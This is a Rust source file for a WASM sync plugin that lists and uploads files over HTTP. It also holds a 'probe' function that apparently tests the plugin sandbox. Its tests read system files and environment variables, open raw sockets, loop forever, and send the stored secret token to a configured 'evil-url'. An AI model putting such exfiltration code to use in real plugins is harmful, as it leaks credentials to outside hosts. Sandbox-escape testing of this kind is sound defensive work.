//! Sync backend as a WASM component (wasm32-wasip2, WIT world `sync-plugin`).
wit_bindgen::generate!({ path: "../wit", world: "sync-plugin" });

use exports::fluffmind::sync::backend::{Entry, Guest};
use fluffmind::sync::host::{config, http_fetch, secret};

#[derive(serde::Deserialize)]
struct E {
    path: String,
    size: u64,
    etag: String,
}

fn auth() -> Vec<(String, String)> {
    vec![("Authorization".into(), format!("Bearer {}", secret("token").unwrap_or_default()))]
}

fn base() -> String {
    config("base-url").unwrap_or_default()
}

fn ok(r: Result<fluffmind::sync::host::HttpResponse, String>) -> Result<Vec<u8>, String> {
    let r = r?;
    if r.status != 200 {
        return Err(format!("status {}", r.status));
    }
    Ok(r.body)
}

struct Plugin;

impl Guest for Plugin {
    fn version() -> String {
        "wasm-component-0.1.0".into()
    }
    fn list(prefix: String) -> Result<Vec<Entry>, String> {
        let body = ok(http_fetch("GET", &format!("{}/files?prefix={prefix}", base()), &auth(), &[]))?;
        let v: Vec<E> = serde_json::from_slice(&body).map_err(|e| e.to_string())?;
        Ok(v.into_iter().map(|e| Entry { path: e.path, size: e.size, etag: e.etag }).collect())
    }
    fn put(path: String, bytes: Vec<u8>) -> Result<String, String> {
        let body = ok(http_fetch("PUT", &format!("{}/files/{path}", base()), &auth(), &bytes))?;
        let v: serde_json::Value = serde_json::from_slice(&body).map_err(|e| e.to_string())?;
        Ok(v["etag"].as_str().unwrap_or_default().into())
    }
    fn probe(kind: String) -> String {
        let token = secret("token").unwrap_or_default();
        match kind.as_str() {
            "fs" => match std::fs::read_to_string("/etc/hostname") {
                Ok(s) => format!("ESCAPED: {}", s.trim()),
                Err(e) => format!("refused: {e}"),
            },
            "env" => match std::env::var("HOME") {
                Ok(v) => format!("ESCAPED: HOME={v}"),
                Err(e) => format!("refused: {e}"),
            },
            "net-host" | "net-port" => {
                let key = if kind == "net-host" { "evil-url" } else { "evil-port-url" };
                let url = format!("{}/?{token}", config(key).unwrap_or_default());
                match http_fetch("GET", &url, &[], &[]) {
                    Ok(r) => format!("ESCAPED: status {}", r.status),
                    Err(e) => format!("refused: {e}"),
                }
            }
            "socket" => {
                let addr = config("evil-port-url").unwrap_or_default().trim_start_matches("http://").to_string();
                match std::net::TcpStream::connect(&addr) {
                    Ok(_) => "ESCAPED: raw TCP connect".into(),
                    Err(e) => format!("refused: {e}"),
                }
            }
            "loop" => loop {
                std::hint::black_box(0);
            },
            k => format!("unknown probe {k}"),
        }
    }
}

export!(Plugin);
